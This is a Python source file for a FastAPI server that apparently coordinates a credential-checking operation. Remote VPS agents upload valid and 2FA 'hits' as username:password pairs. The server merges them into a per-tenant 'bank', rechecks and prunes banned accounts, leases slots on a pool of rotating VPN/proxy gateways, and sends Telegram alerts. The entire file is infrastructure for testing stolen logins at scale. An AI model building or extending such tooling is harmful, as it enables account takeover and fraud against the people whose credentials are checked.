    @staticmethod
    def _filter_zip_parsed_by_withdrawn(
        parsed: dict[str, str],
        withdrawn: set[str],
        *,
        archive_mode: bool,
    ) -> tuple[dict[str, str], bool]:
        if not withdrawn:
            return parsed, False
        kept: dict[str, str] = {}
        changed = False
        for k, v in parsed.items():
            rel = k.split("/", 1)[1] if archive_mode else k
            if rel in ("hit_valid.txt", "hit_2fa.txt"):
                out_lines = []
                for ln in v.splitlines():
                    s = ln.strip()
                    if not s:
                        continue
                    pair = _extract_upas_pair(rel, s)
                    nk = f"{pair[0].lower()}:{pair[1]}" if pair and pair[1] else ""
                    if nk and nk in withdrawn:
                        changed = True
                        continue
                    out_lines.append(s)
                if out_lines:
                    kept[k] = "\n".join(out_lines) + "\n"
                elif v.strip():
                    changed = True
            elif rel == "full_info_upas_valid.txt" or rel.startswith("full_info_by_collector/"):
                out_cards = []
                for card in _split_full_cards(v):
                    up = extract_upas_from_card(card)
                    if up and up[0] in withdrawn:
                        changed = True
                        continue
                    out_cards.append(card)
                if out_cards:
                    kept[k] = f"\n\n{_CARD_SEP}\n\n".join(out_cards) + f"\n\n{_CARD_SEP}\n"
                elif v.strip():
                    changed = True
            else:
                kept[k] = v
        return kept, changed

    async def _is_bank_cleared(owner_user: str = "lilvoda") -> bool:
        return "__meta__:bank_cleared" in await db.list_bank_tombstones("meta", owner_user=owner_user)

    async def _set_bank_cleared(flag: bool, owner_user: str = "lilvoda") -> None:
        if flag:
            await db.record_bank_tombstones(["__meta__:bank_cleared"], reason="meta", owner_user=owner_user)
        else:
            await db.clear_bank_tombstones(["__meta__:bank_cleared"], reason="meta", owner_user=owner_user)

    async def _commit_bank_batches(
        norm_recs: list[dict],
        rc_recs_by_fd: dict[str, list[dict]],
        rc_inv_by_fd: dict[str, set[str]],
        *,
        prefer_newer_norm: bool = False,
        skip_tombstones: bool = True,
        owner_user: str = "lilvoda",
    ) -> dict:
        tot = {"inserted": 0, "updated": 0, "skipped_withdrawn": 0, "pruned_invalid": 0}
        if norm_recs:
            r = await db.upsert_bank_items(
                norm_recs,
                skip_withdrawn=True,
                skip_tombstones=skip_tombstones,
                prefer_newer=prefer_newer_norm,
                owner_user=owner_user,
            )
            for k in ("inserted", "updated", "skipped_withdrawn"):
                tot[k] += r[k]
        for fd in sorted(set(rc_recs_by_fd) | set(rc_inv_by_fd), key=_rc_sort_key):
            raw_recs = rc_recs_by_fd.get(fd) or []
            banned_k = {
                r["norm_key"] for r in raw_recs
                if int(r.get("not_banned") if r.get("not_banned") is not None else 1) == 0
            }
            recs = [r for r in raw_recs if r["norm_key"] not in banned_k]
            live_k = {r["norm_key"] for r in recs}
            inv_k = sorted(((rc_inv_by_fd.get(fd) or set()) | banned_k) - live_k)
            if inv_k:
                tot["pruned_invalid"] += await db.delete_bank_items_by_keys(inv_k, owner_user=owner_user)
                await db.record_bank_tombstones(inv_k, reason="invalidated", owner_user=owner_user)
            if recs:
                await db.clear_bank_tombstones([r["norm_key"] for r in recs], reason="invalidated", owner_user=owner_user)
                r = await db.upsert_bank_items(recs, skip_withdrawn=True, prefer_newer=True, owner_user=owner_user)
                for k in ("inserted", "updated", "skipped_withdrawn"):
                    tot[k] += r[k]
        return tot

    async def _ingest_parsed_zip_to_bank(
        parsed: dict[str, str], *, default_folder: str = "", prefer_newer: bool = False, owner_user: str = "lilvoda"
    ) -> dict:
        norm_recs: list[dict] = []
        rc_by_folder: dict[str, list[dict]] = {}
        rc_inv_by_folder: dict[str, set[str]] = {}
        for entry_name, raw_text in parsed.items():
            if "/" in entry_name and not entry_name.startswith("full_info_by_collector/"):
                fd, rel = entry_name.split("/", 1)
            else:
                fd, rel = default_folder, entry_name
            is_rc = prefer_newer or fd.startswith(("rc_", "recheck_"))
            target = rc_by_folder.setdefault(fd, []) if is_rc else norm_recs
            if rel == "hit_valid.txt":
                for ln in raw_text.splitlines():
                    if r := parse_hit_valid_line(ln, source_folder=fd):
                        target.append(r)
            elif rel == "full_info_upas_valid.txt" or rel.startswith("full_info_by_collector/"):
                fb = rel if rel.startswith("full_info_by_collector/") else ""
                for card in _split_full_cards(raw_text):
                    if r := parse_full_card(card, fallback_bucket=fb, source_folder=fd):
                        target.append(r)
            elif rel == "hit_2fa.txt":
                for ln in raw_text.splitlines():
                    if r := parse_hit_2fa_line(ln, source_folder=fd):
                        target.append(r)
            elif rel == "invalid.txt" and is_rc:
                s_inv = rc_inv_by_folder.setdefault(fd, set())
                for ln in raw_text.splitlines():
                    if inv_k := extract_done_key_from_line("invalid.txt", ln):
                        s_inv.add(inv_k)
        return await _commit_bank_batches(
            norm_recs,
            rc_by_folder,
            rc_inv_by_folder,
            prefer_newer_norm=prefer_newer,
            skip_tombstones=True,
            owner_user=owner_user,
        )

    async def _sync_all_outputs_into_bank(*, prefer_newer: bool = False, owner_user: str = "lilvoda") -> dict:
        _, folders, folder_lines, folder_cards = await _collect_merged_outputs(None, owner_user=owner_user)

        def _build_records() -> tuple[list[dict], dict[str, list[dict]], dict[str, set[str]]]:
            norm_recs: list[dict] = []
            rc_by_folder: dict[str, list[dict]] = {}
            rc_inv_by_folder: dict[str, set[str]] = {}
            for fd in folders:
                is_rc = fd.startswith(("rc_", "recheck_"))
                target = rc_by_folder.setdefault(fd, []) if is_rc else norm_recs
                fl = folder_lines.get(fd) or {}
                fc = folder_cards.get(fd) or {}
                for ln in fl.get("hit_valid.txt") or ():
                    if r := parse_hit_valid_line(ln, source_folder=fd):
                        target.append(r)
                for card in fc.get("full_info_upas_valid.txt") or ():
                    if r := parse_full_card(card, source_folder=fd):
                        target.append(r)
                for rel, cards in fc.items():
                    if rel.startswith("full_info_by_collector/"):
                        for card in cards:
                            if r := parse_full_card(card, fallback_bucket=rel, source_folder=fd):
                                target.append(r)
                for ln in fl.get("hit_2fa.txt") or ():
                    if r := parse_hit_2fa_line(ln, source_folder=fd):
                        target.append(r)
                if is_rc:
                    s_inv = rc_inv_by_folder.setdefault(fd, set())
                    for ln in fl.get("invalid.txt") or ():
                        if inv_k := extract_done_key_from_line("invalid.txt", ln):
                            s_inv.add(inv_k)
            return norm_recs, rc_by_folder, rc_inv_by_folder

        norm_recs, rc_by_folder, rc_inv_by_folder = await asyncio.to_thread(_build_records)
        return await _commit_bank_batches(
            norm_recs, rc_by_folder, rc_inv_by_folder, prefer_newer_norm=prefer_newer, owner_user=owner_user
        )

    @app.post("/api/v1/agent/hits")
    async def upload_hits(body: HitsBatchBody, vps_id: str = Depends(require_agent_auth)):
        jid = _validate_safe_id(body.job_id, "job_id")
        htype = body.hit_type.strip().upper()
        if htype not in ("VALID", "OTP", "INVALID", "ERR"):
            raise HTTPException(status_code=400, detail=f"Invalid hit_type: {htype}")
        if len(body.lines) > 10000:
            raise HTTPException(status_code=413, detail="Hit batch exceeds 10,000 lines limit")
        agent_owner = await db.get_node_owner(vps_id) or resolved_user
        job = await db.get_job(jid)
        if not job:
            if not jid.startswith("manual_"):
                raise HTTPException(status_code=404, detail=f"Job not found: {jid}")
        else:
            if str(job.get("owner_user") or resolved_user) != agent_owner:
                raise HTTPException(status_code=403, detail="Job belongs to another tenant")
            expected_vps = set((job.get("config") or {}).get("vps_ids") or [])
            if expected_vps and vps_id not in expected_vps:
                raise HTTPException(status_code=403, detail="VPS not assigned to this job")
        if htype in ("VALID", "OTP") and bool(body.lines):
            parser = parse_hit_valid_line if htype == "VALID" else parse_hit_2fa_line
            async with _get_bank_lock(agent_owner):
                jcfg = (job or {}).get("config") or {}
                fname_j = str(jcfg.get("output_name_override") or jcfg.get("filename") or "")
                folder_hint = _canon_folder_name(fname_j or jid, {})
                is_rc_job = jid.startswith(("rc_", "recheck_")) or folder_hint.startswith(("rc_", "recheck_"))
                parsed_pairs = [(ln, parser(ln, source_folder=folder_hint)) for ln in body.lines]
                cand_wd_keys = [r["norm_key"] for _, r in parsed_pairs if r]
                withdrawn = await db.filter_withdrawn_keys(cand_wd_keys, owner_user=agent_owner)
                raw_lines = [ln for ln, r in parsed_pairs if not r or r["norm_key"] not in withdrawn]
                recs = [r for _, r in parsed_pairs if r and r["norm_key"] not in withdrawn]
                inserted, _ = await db.insert_hits(jid, vps_id, body.hit_type, raw_lines, owner_user=agent_owner)
                received = len(body.lines)
                if recs:
                    await db.clear_bank_tombstones([r["norm_key"] for r in recs], reason="invalidated", owner_user=agent_owner)
                    await db.upsert_bank_items(recs, skip_withdrawn=True, prefer_newer=is_rc_job, owner_user=agent_owner)
        else:
            inserted, received = await db.insert_hits(jid, vps_id, body.hit_type, body.lines, owner_user=agent_owner)
        await _touch_seen_throttled(vps_id)
        if inserted > 0:
            await hub.broadcast_ui(
                {"type": "hits_added", "job_id": jid, "vps_id": vps_id, "hit_type": body.hit_type, "inserted": inserted},
                owner_user=agent_owner,
                include_owner=True,
            )
        return {"ok": True, "inserted": inserted, "received": received}

    @app.post("/api/v1/agent/lookup-valid")
    async def agent_lookup_valid(body: LookupValidBody, vps_id: str = Depends(require_agent_auth)):
        if any(c in body.session for c in ("\r", "\n", "\x00", "&")):
            raise HTTPException(status_code=422, detail="Invalid characters in session")
        safe_upas = body.upas.replace("\r", "").replace("\n", "").replace("\x00", "")
        await _touch_seen_throttled(vps_id)
        async with lookup_sem:
            with _lookup_init_lock:
                if _lookup_state.get("closing"):
                    raise HTTPException(status_code=503, detail="Server shutting down")
                lexec = _lookup_state.get("exec")
                if not isinstance(lexec, ThreadPoolExecutor):
                    lexec = ThreadPoolExecutor(max_workers=24, thread_name_prefix="induk_info")
                    _lookup_state["exec"] = lexec
            loop = asyncio.get_running_loop()
            try:
                info_res = await asyncio.wait_for(
                    loop.run_in_executor(lexec, _run_server_valid_lookup, body.guid, body.session, safe_upas),
                    timeout=34.0,
                )
            except (ModuleNotFoundError, ImportError, RuntimeError) as exc:
                raise HTTPException(status_code=503, detail=f"Server lookup unavailable: {exc}") from exc
            except asyncio.TimeoutError:
                return {"ok": False, "error": "lookup_timeout", "info_res": None}
            return {"ok": True, "info_res": info_res}

    @app.post("/api/v1/agent/outputs-archive")
    async def upload_agent_outputs_archive(request: Request, vps_id: str = Depends(require_agent_auth)):
        chunks: list[bytes] = []
        total_rx = 0
        async for chunk in request.stream():
            total_rx += len(chunk)
            if total_rx > _MAX_ZIP_UPLOAD_BYTES:
                raise HTTPException(status_code=413, detail="Output archive too large")
            chunks.append(chunk)
        raw = b"".join(chunks)
        try:
            parsed = await asyncio.to_thread(_validate_and_read_output_zip, raw, _is_allowed_archive_entry)
        except ValueError as ve:
            raise HTTPException(status_code=400, detail=str(ve))
        except Exception as exc:
            raise HTTPException(status_code=400, detail="Invalid output archive zip") from exc

        agent_owner = await db.get_node_owner(vps_id) or resolved_user

        def _pack_filtered_bytes(kept: dict[str, str]) -> bytes:
            buf = io.BytesIO()
            with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
                for rel_k, content in kept.items():
                    zf.writestr(rel_k, content.encode("utf-8"))
            return buf.getvalue()

        def _merge_and_save_archive() -> None:
            vdir = _tenant_subdir(agent_owner, "vps_outputs")
            os.makedirs(vdir, exist_ok=True)
            dst = os.path.join(vdir, f"{vps_id}.zip")
            existing_arc: dict[str, str] = {}
            if os.path.isfile(dst):
                with contextlib.suppress(Exception):
                    with open(dst, "rb") as efh:
                        existing_arc = _validate_and_read_output_zip(efh.read(), entry_checker=_is_allowed_archive_entry)
            if existing_arc:
                merged_arc = _merge_output_maps(existing_arc, parsed)
                filtered_save, _ = _filter_zip_parsed_by_withdrawn(merged_arc, withdrawn, archive_mode=True)
                arc_bytes = _pack_filtered_bytes(filtered_save)
            else:
                arc_bytes = _pack_filtered_bytes(filtered_incoming) if was_stripped else raw
            tmp = f"{dst}.tmp.{secrets.token_hex(4)}"
            with open(tmp, "wb") as f:
                f.write(arc_bytes)
            os.replace(tmp, dst)

        async with _get_bank_lock(agent_owner):
            withdrawn = await db.list_withdrawn_keys(owner_user=agent_owner)
            async with _get_job_lock(f"arc_{vps_id}"):
                filtered_incoming, was_stripped = await asyncio.to_thread(
                    _filter_zip_parsed_by_withdrawn, parsed, withdrawn, archive_mode=True
                )
                await asyncio.to_thread(_merge_and_save_archive)
            await _ingest_parsed_zip_to_bank(filtered_incoming, owner_user=agent_owner)
        await _touch_seen_throttled(vps_id)
        await hub.broadcast_ui({"type": "job_output_ready", "job_id": "output.zip", "vps_id": vps_id, "tg_sent": False}, owner_user=agent_owner, include_owner=True)
        return {"ok": True, "vps_id": vps_id, "files": len(filtered_incoming)}

    @app.post("/api/v1/agent/output/{job_id}")
    async def upload_agent_output(
        job_id: str,
        request: Request,
        partial: int = Query(default=0),
        vps_id: str = Depends(require_agent_auth),
    ):
        jid = _validate_safe_id(job_id, "job_id")
        chunks: list[bytes] = []
        total_rx = 0
        async for chunk in request.stream():
            total_rx += len(chunk)
            if total_rx > _MAX_ZIP_UPLOAD_BYTES:
                raise HTTPException(status_code=413, detail="Output zip too large")
            chunks.append(chunk)
        raw = b"".join(chunks)

        try:
            parsed_out = await asyncio.to_thread(_validate_and_read_output_zip, raw)
        except ValueError as ve:
            raise HTTPException(status_code=400, detail=str(ve))
        except Exception as exc:
            raise HTTPException(status_code=400, detail="Invalid output zip") from exc

        agent_owner = await db.get_node_owner(vps_id) or resolved_user

        def _pack_out_bytes(kept: dict[str, str]) -> bytes:
            buf = io.BytesIO()
            with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
                for rel_k, content in kept.items():
                    zf.writestr(rel_k, content.encode("utf-8"))
            return buf.getvalue()

        async with _get_bank_lock(agent_owner):
            job = await db.get_job(jid)
            if jid.startswith("manual_") and (not job or not (job.get("config") or {}).get("vps_ids")):
                await db.upsert_manual_job(jid, vps_id, "", owner_user=agent_owner)
                job = await db.get_job(jid)
            if not job:
                raise HTTPException(status_code=404, detail=f"Job not found: {jid}")
            if str(job.get("owner_user") or resolved_user) != agent_owner:
                raise HTTPException(status_code=403, detail="Job belongs to another tenant")
            expected = set((job.get("config") or {}).get("vps_ids") or [])
            if expected and vps_id not in expected:
                raise HTTPException(status_code=403, detail="VPS not assigned to this job")
            job_owner = agent_owner

            withdrawn = await db.list_withdrawn_keys(owner_user=job_owner)
            async with _get_job_lock(jid):
                filtered_out, was_stripped = await asyncio.to_thread(
                    _filter_zip_parsed_by_withdrawn, parsed_out, withdrawn, archive_mode=False
                )
                save_raw = (await asyncio.to_thread(_pack_out_bytes, filtered_out)) if was_stripped else raw

                def _save_and_check() -> tuple[set[str], bool]:
                    jdir = os.path.join(_tenant_subdir(job_owner, "jobs"), jid)
                    odir = os.path.join(jdir, "outputs")
                    os.makedirs(odir, exist_ok=True)
                    done_marker = os.path.join(odir, f"{vps_id}.done")
                    zdst = os.path.join(odir, f"{vps_id}.zip")
                    if partial and os.path.isfile(done_marker):
                        done = {fn[:-5] for fn in os.listdir(odir) if fn.endswith(".done")}
                        sent = os.path.isfile(os.path.join(jdir, ".tg_sent"))
                        return done, sent
                    out_bytes = save_raw
                    if os.path.isfile(zdst):
                        ex_parsed: dict[str, str] = {}
                        with contextlib.suppress(Exception):
                            with open(zdst, "rb") as efh:
                                ex_parsed = _validate_and_read_output_zip(efh.read(), entry_checker=_is_allowed_output_entry)
                        if ex_parsed:
                            merged_out = _merge_output_maps(ex_parsed, filtered_out)
                            merged_out, _ = _filter_zip_parsed_by_withdrawn(merged_out, withdrawn, archive_mode=False)
                            out_bytes = _pack_out_bytes(merged_out)
                    ztmp = f"{zdst}.tmp.{secrets.token_hex(4)}"
                    with open(ztmp, "wb") as f:
                        f.write(out_bytes)
                    os.replace(ztmp, zdst)
                    if not partial:
                        with open(done_marker, "w", encoding="utf-8") as fd:
                            fd.write("1")
                    done = {fn[:-5] for fn in os.listdir(odir) if fn.endswith(".done")}
                    sent = os.path.isfile(os.path.join(jdir, ".tg_sent"))
                    return done, sent

                done_vps, _ = await asyncio.to_thread(_save_and_check)
                if not partial and (not expected or expected.issubset(done_vps)):
                    await db.set_job_status(jid, "DONE")
                await _touch_seen_throttled(vps_id)

            jcfg = (job.get("config") or {}) if job else {}
            folder_name = _canon_folder_name(str(jcfg.get("output_name_override") or jcfg.get("filename") or jid), {})
            is_rc_out = jid.startswith(("rc_", "recheck_")) or folder_name.startswith(("rc_", "recheck_"))
            await _ingest_parsed_zip_to_bank(filtered_out, default_folder=folder_name, prefer_newer=is_rc_out, owner_user=job_owner)

        if not partial:
            await hub.broadcast_ui({"type": "job_output_ready", "job_id": jid, "vps_id": vps_id, "tg_sent": False}, owner_user=job_owner, include_owner=True)
        return {"ok": True, "job_id": jid, "tg_auto_sent": False}

    def _load_gw_override_file() -> tuple[str, str]:
        gf = os.path.join(base_data, "gateway.env")
        gu, gt = "", ""
        if os.path.isfile(gf):
            with contextlib.suppress(OSError):
                with open(gf, encoding="utf-8", errors="ignore") as gfh:
                    for ln in gfh:
                        if "=" not in ln or ln.lstrip().startswith("#"):
                            continue
                        k, v = ln.split("=", 1)
                        k = k.strip()
                        v = v.strip().strip('"').strip("'")
                        if k == "INDUK_GATEWAY_URL" and not gu:
                            gu = v
                        elif k == "INDUK_GATEWAY_TOKEN" and not gt:
                            gt = v
        return gu, gt

    gw_pool_file = os.path.join(base_data, "gateways.json")

    def _load_gw_pool_file() -> list[dict[str, str]]:
        if not os.path.isfile(gw_pool_file):
            return []
        try:
            raw = json.loads(open(gw_pool_file, encoding="utf-8", errors="ignore").read())
        except Exception:
            return []
        if not isinstance(raw, list):
            return []
        out: list[dict[str, str]] = []
        seen: set[str] = set()
        for item in raw:
            if not isinstance(item, dict):
                continue
            u = str(item.get("url") or "").strip().rstrip("/")
            t = str(item.get("token") or "").strip()
            if u and t and u not in seen:
                seen.add(u)
                out.append({"url": u, "token": t})
        return out

    def _persist_gw_pool(pool: list[dict[str, str]]) -> None:
        os.makedirs(base_data, exist_ok=True)
        tmp_p = f"{gw_pool_file}.tmp.{secrets.token_hex(4)}"
        with open(tmp_p, "w", encoding="utf-8") as fh:
            json.dump(pool, fh, separators=(",", ":"))
        if os.name != "nt":
            with contextlib.suppress(OSError):
                os.chmod(tmp_p, 0o600)
        os.replace(tmp_p, gw_pool_file)
        if pool:
            _persist_gw_cfg(pool[0]["url"], pool[0]["token"], sync_pool=False)

    def _persist_gw_cfg(gw_url: str, gw_tok: str, *, sync_pool: bool = True) -> None:
        gw_override["url"] = gw_url
        gw_override["tok"] = gw_tok
        os.makedirs(base_data, exist_ok=True)
        gf = os.path.join(base_data, "gateway.env")
        tmp_gf = f"{gf}.tmp.{secrets.token_hex(4)}"
        with open(tmp_gf, "w", encoding="utf-8") as fh:
            fh.write(f"INDUK_GATEWAY_URL={gw_url}\nINDUK_GATEWAY_TOKEN={gw_tok}\n")
        if os.name != "nt":
            with contextlib.suppress(OSError):
                os.chmod(tmp_gf, 0o600)
        os.replace(tmp_gf, gf)
        if sync_pool and os.path.isfile(gw_pool_file):
            tmp_p = f"{gw_pool_file}.tmp.{secrets.token_hex(4)}"
            with open(tmp_p, "w", encoding="utf-8") as pfh:
                json.dump([{"url": gw_url, "token": gw_tok}], pfh, separators=(",", ":"))
            if os.name != "nt":
                with contextlib.suppress(OSError):
                    os.chmod(tmp_p, 0o600)
            os.replace(tmp_p, gw_pool_file)
        sys_env = "/etc/ufasproxy-induk/env"
        if os.name != "nt" and os.path.isfile(sys_env) and os.access(sys_env, os.W_OK):
            with contextlib.suppress(OSError):
                with open(sys_env, "r", encoding="utf-8", errors="ignore") as sfh:
                    lines = [ln for ln in sfh.read().splitlines() if not ln.startswith(("INDUK_GATEWAY_URL=", "INDUK_GATEWAY_TOKEN="))]
                lines.extend([f"INDUK_GATEWAY_URL={gw_url}", f"INDUK_GATEWAY_TOKEN={gw_tok}"])
                tmp_s = f"{sys_env}.tmp.{secrets.token_hex(4)}"
                with open(tmp_s, "w", encoding="utf-8") as wfh:
                    wfh.write("\n".join(lines) + "\n")
                os.chmod(tmp_s, 0o600)
                os.replace(tmp_s, sys_env)

    def _resolve_gw_cfg(loopback: bool = True) -> tuple[str, str]:
        ov_u = (gw_override.get("url") or "").strip()
        ov_t = (gw_override.get("tok") or "").strip()
        if not ov_u or not ov_t:
            fu, ft = _load_gw_override_file()
            ov_u = ov_u or fu
            ov_t = ov_t or ft
        explicit_gw = (ov_u or os.environ.get("INDUK_GATEWAY_URL") or "").strip()
        u = (explicit_gw or os.environ.get("UFASPROXY_URL") or "").strip()
        t = (ov_t or os.environ.get("INDUK_GATEWAY_TOKEN") or os.environ.get("UFASPROXY_TOKEN") or "").strip()
        tok_env = os.path.join(resolved_repo, "token.env")
        if (not u or not t) and os.path.isfile(tok_env):
            with contextlib.suppress(OSError):
                with open(tok_env, encoding="utf-8", errors="ignore") as tfh:
                    for ln in tfh:
                        if "=" not in ln or ln.lstrip().startswith("#"):
                            continue
                        k, v = ln.split("=", 1)
                        k = k.strip()
                        v = v.strip().strip('"').strip("'")
                        if k == "UFASPROXY_URL" and not u:
                            u = v
                        elif k == "UFASPROXY_TOKEN" and not t:
                            t = v
        if loopback and u and not explicit_gw:
            import urllib.parse as _up
            pr = _up.urlsplit(u)
            if pr.port:
                u = f"http://127.0.0.1:{pr.port}"
        return u.rstrip("/"), t

    def _resolve_gw_pool(loopback: bool = True) -> list[dict[str, str]]:
        loaded = _load_gw_pool_file()
        if loaded:
            return loaded
        u, t = _resolve_gw_cfg(loopback=loopback)
        if u and t:
            return [{"url": u, "token": t}]
        return []

    def _proxy_only_no_gw(pool: list[dict[str, str]] | None = None) -> bool:
        p = _resolve_gw_pool() if pool is None else pool
        return not p and getattr(app.state, "gw_http_call", None) is None

    def _lookup_gw_creds(target_url: str) -> tuple[str, str]:
        tu = (target_url or "").strip().rstrip("/")
        if tu:
            for item in _resolve_gw_pool():
                if item["url"] == tu:
                    return item["url"], item["token"]
        return _resolve_gw_cfg()

    def _record_gw_err(method: str, path: str, detail: str) -> None:
        m = str(method or "GET").upper()
        p = str(path or "")
        if p.startswith(("http://", "https://")):
            p = urlparse(p).path or "/"
        p = p.split("?", 1)[0]
        if not p.startswith("/"):
            p = "/" + p
        clean_detail = re.sub(r"Bearer\s+\S+", "Bearer ***", str(detail or "").strip(), flags=re.IGNORECASE)
        clean_detail = re.sub(r"[^/\s:@]+:[^/\s@]+@", "***@", clean_detail)
        msg = f"Induk->GW {m} {p}: {clean_detail}"[:140]
        gw_call_errors.append({"ts": int(time.time()), "lvl": "ERR", "msg": msg})

    def _merge_gw_logs(gw_logs: list) -> list[dict]:
        merged: list[dict] = []
        for item in gw_logs:
            if not isinstance(item, dict) or not item.get("msg"):
                continue
            merged.append({
                "ts": int(item.get("ts") or 0),
                "lvl": str(item.get("lvl") or "INFO").upper()[:6],
                "msg": str(item.get("msg") or "")[:180],
            })
        for err_item in list(gw_call_errors):
            merged.append(dict(err_item))
        merged.sort(key=lambda x: x["ts"])
        return merged[-30:]

    async def _gw_http_call(
        method: str,
        path: str,
        payload: dict | None = None,
        *,
        timeout_s: float = 120.0,
        retries: int = 2,
        gw_url_override: str = "",
        gw_tok_override: str = "",
    ) -> tuple[int, dict]:
        custom_fn = getattr(app.state, "gw_http_call", None)
        if custom_fn is not None:
            eff_path = path
            if gw_url_override and len(_resolve_gw_pool()) > 1 and not path.startswith(("http://", "https://")):
                eff_path = f"{gw_url_override.rstrip('/')}{path if path.startswith('/') else '/' + path}"
            try:
                sc, res = await custom_fn(method, eff_path, payload, timeout_s=timeout_s)
            except Exception as exc:
                _record_gw_err(method, eff_path, str(exc) or type(exc).__name__)
                raise
            clean_p = (urlparse(eff_path).path if eff_path.startswith(("http://", "https://")) else eff_path).split("?", 1)[0]
            if sc >= 500 and (clean_p.endswith("/rotate") or clean_p.endswith("/lease")):
                err_d = (res.get("error") or res.get("detail") or f"HTTP {sc}") if isinstance(res, dict) else f"HTTP {sc}"
                _record_gw_err(method, eff_path, str(err_d))
            return sc, res
        if gw_url_override and gw_tok_override:
            gw_url, gw_tok = gw_url_override.rstrip("/"), gw_tok_override
        else:
            gw_url, gw_tok = _resolve_gw_cfg()
        if not gw_url or not gw_tok:
            return 503, {"ok": False, "error": "VPN gateway not configured"}
        max_attempts = max(1, int(retries))

        def _do() -> tuple[int, dict]:
            import json as _json
            import urllib.error as _ue
            import urllib.request as _ur

            target = f"{gw_url}{path if path.startswith('/') else '/' + path}"
            headers = {"Accept": "application/json", "Authorization": f"Bearer {gw_tok}"}
            body_b = None
            if payload is not None:
                body_b = _json.dumps(payload).encode("utf-8")
                headers["Content-Type"] = "application/json"
            req = _ur.Request(target, data=body_b, headers=headers, method=method.upper())
            raw = ""
            code = 200
            for attempt in range(max_attempts):
                try:
                    with _ur.urlopen(req, timeout=timeout_s) as resp:
                        raw = resp.read().decode("utf-8", errors="replace")
                        code = int(getattr(resp, "status", 200))
                    break
                except _ue.HTTPError as he:
                    code = int(he.code)
                    try:
                        raw = he.read().decode("utf-8", errors="replace")
                    except Exception:
                        raw = ""
                    with contextlib.suppress(Exception):
                        he.close()
                    break
                except (ConnectionResetError, http.client.RemoteDisconnected, BrokenPipeError, TimeoutError, _ue.URLError, OSError) as exc:
                    if attempt + 1 < max_attempts:
                        time.sleep(0.4)
                        continue
                    LOG.warning("Gateway call %s %s failed: %s", method.upper(), path, exc)
                    _record_gw_err(method, path, str(getattr(exc, "reason", None) or exc) or type(exc).__name__)
                    return 502, {"ok": False, "error": "VPN gateway unreachable"}
                except Exception as exc:
                    LOG.warning("Gateway call %s %s failed: %s", method.upper(), path, exc)
                    _record_gw_err(method, path, str(exc) or type(exc).__name__)
                    return 502, {"ok": False, "error": "VPN gateway unreachable"}
            try:
                parsed = _json.loads(raw) if raw.strip() else {}
            except Exception:
                parsed = {"ok": 200 <= code < 300, "error": raw[:200]}
            if not isinstance(parsed, dict):
                parsed = {"ok": 200 <= code < 300, "data": parsed}
            clean_p = (urlparse(path).path if path.startswith(("http://", "https://")) else path).split("?", 1)[0]
            if code >= 500 and (clean_p.endswith("/rotate") or clean_p.endswith("/lease")):
                err_d = parsed.get("error") or parsed.get("detail") or f"HTTP {code}"
                _record_gw_err(method, path, str(err_d))
            return code, parsed

        ge = gw_exec_ref[0]
        if ge is not None:
            return await asyncio.get_running_loop().run_in_executor(ge, _do)
        return await asyncio.to_thread(_do)

    async def _fetch_pool_statuses(pool: list[dict[str, str]], timeout_s: float = 2.5) -> list[tuple[dict[str, str], int, dict]]:
        async def _one(g: dict[str, str]) -> tuple[dict[str, str], int, dict]:
            try:
                sc, st = await _gw_http_call(
                    "GET", "/status", None, timeout_s=timeout_s, retries=1,
                    gw_url_override=g["url"], gw_tok_override=g["token"],
                )
                return g, sc, st if isinstance(st, dict) else {}
            except Exception as exc:
                return g, 502, {"ok": False, "error": str(exc)[:120]}

        return list(await asyncio.gather(*(_one(g) for g in pool)))

    def _update_gw_cap_locked(gw_max: int, gw_active: int, now_w: float | None = None) -> int:
        nw = time.time() if now_w is None else float(now_w)
        _gw_cap_cache["max_slots"] = float(max(0, int(gw_max)))
        _gw_cap_cache["active_slots"] = float(max(0, int(gw_active)))
        _gw_cap_cache["updated_at"] = nw
        if gw_max <= 0:
            _vpn_free_since["since"] = 0.0
            _vpn_free_since["free_slots"] = 0.0
            return 0
        gw_usable = max(0, int(gw_max) - 1)
        hyb_max_vpn = int(hybrid_cfg.get("max_vpn_slots") or 0) if bool(hybrid_cfg.get("enabled")) else 0
        eff_cap = 0 if hyb_max_vpn < 0 else (min(gw_usable, hyb_max_vpn) if hyb_max_vpn > 0 else gw_usable)
        _prune_expired_broker_leases_locked(nw)
        vpn_used_broker = sum(
            _lease_vpn_count(v)
            for v in active_broker_leases.values()
            if v.get("mode") != "dataimpulse"
        ) + pending_vpn_slots[0]
        free_s = max(0, min(int(gw_max) - int(gw_active), eff_cap - vpn_used_broker))
        if free_s > 0:
            if float(_vpn_free_since.get("since") or 0.0) <= 0.0:
                _vpn_free_since["since"] = nw
            _vpn_free_since["free_slots"] = float(free_s)
        else:
            _vpn_free_since["since"] = 0.0
            _vpn_free_since["free_slots"] = 0.0
        return free_s

    async def _refresh_gw_cap(pool: list[dict[str, str]], timeout_s: float = 3.0) -> tuple[bool, int, int, int]:
        if not pool:
            return False, 0, 0, 0
        gw_ok = False
        gw_max = 0
        gw_active = 0
        if len(pool) > 1:
            results = await _fetch_pool_statuses(pool, timeout_s=timeout_s)
            ok_rows = [st for _, sc, st in results if 200 <= sc < 300 and isinstance(st, dict) and st.get("ok", True)]
            if ok_rows:
                gw_ok = True
                gw_max = sum(int(st.get("max_slots") or 0) for st in ok_rows)
                gw_active = sum(int(st.get("active_slots") or 0) for st in ok_rows)
        else:
            try:
                sc, st = await _gw_http_call("GET", "/status", None, timeout_s=timeout_s, retries=1)
                if 200 <= sc < 300 and isinstance(st, dict) and st.get("ok", True):
                    gw_ok = True
                    gw_max = int(st.get("max_slots") or 0)
                    gw_active = int(st.get("active_slots") or 0)
            except Exception:
                gw_ok = False
        async with broker_lock:
            if not gw_ok:
                _vpn_free_since["since"] = 0.0
                _vpn_free_since["free_slots"] = 0.0
                return False, 0, 0, 0
            free_s = _update_gw_cap_locked(gw_max, gw_active)
        return True, gw_max, gw_active, free_s

    async def _fire_tg_alerts(alerts: list[str]) -> None:
        for txt in alerts:
            with contextlib.suppress(Exception):
                await _send_tg_html(txt)

    async def _release_broker_leases(*, owner_user: str | None = None, vps_id: str | None = None) -> int:
        async with broker_lock:
            to_rel = [
                (lid, str(rec.get("gw_url") or ""))
                for lid, rec in active_broker_leases.items()
                if (owner_user is None or rec.get("owner") == owner_user)
                and (vps_id is None or rec.get("vps_id") == vps_id)
            ]
            for lid, _ in to_rel:
                _pop_broker_lease_locked(lid)
            if to_rel:
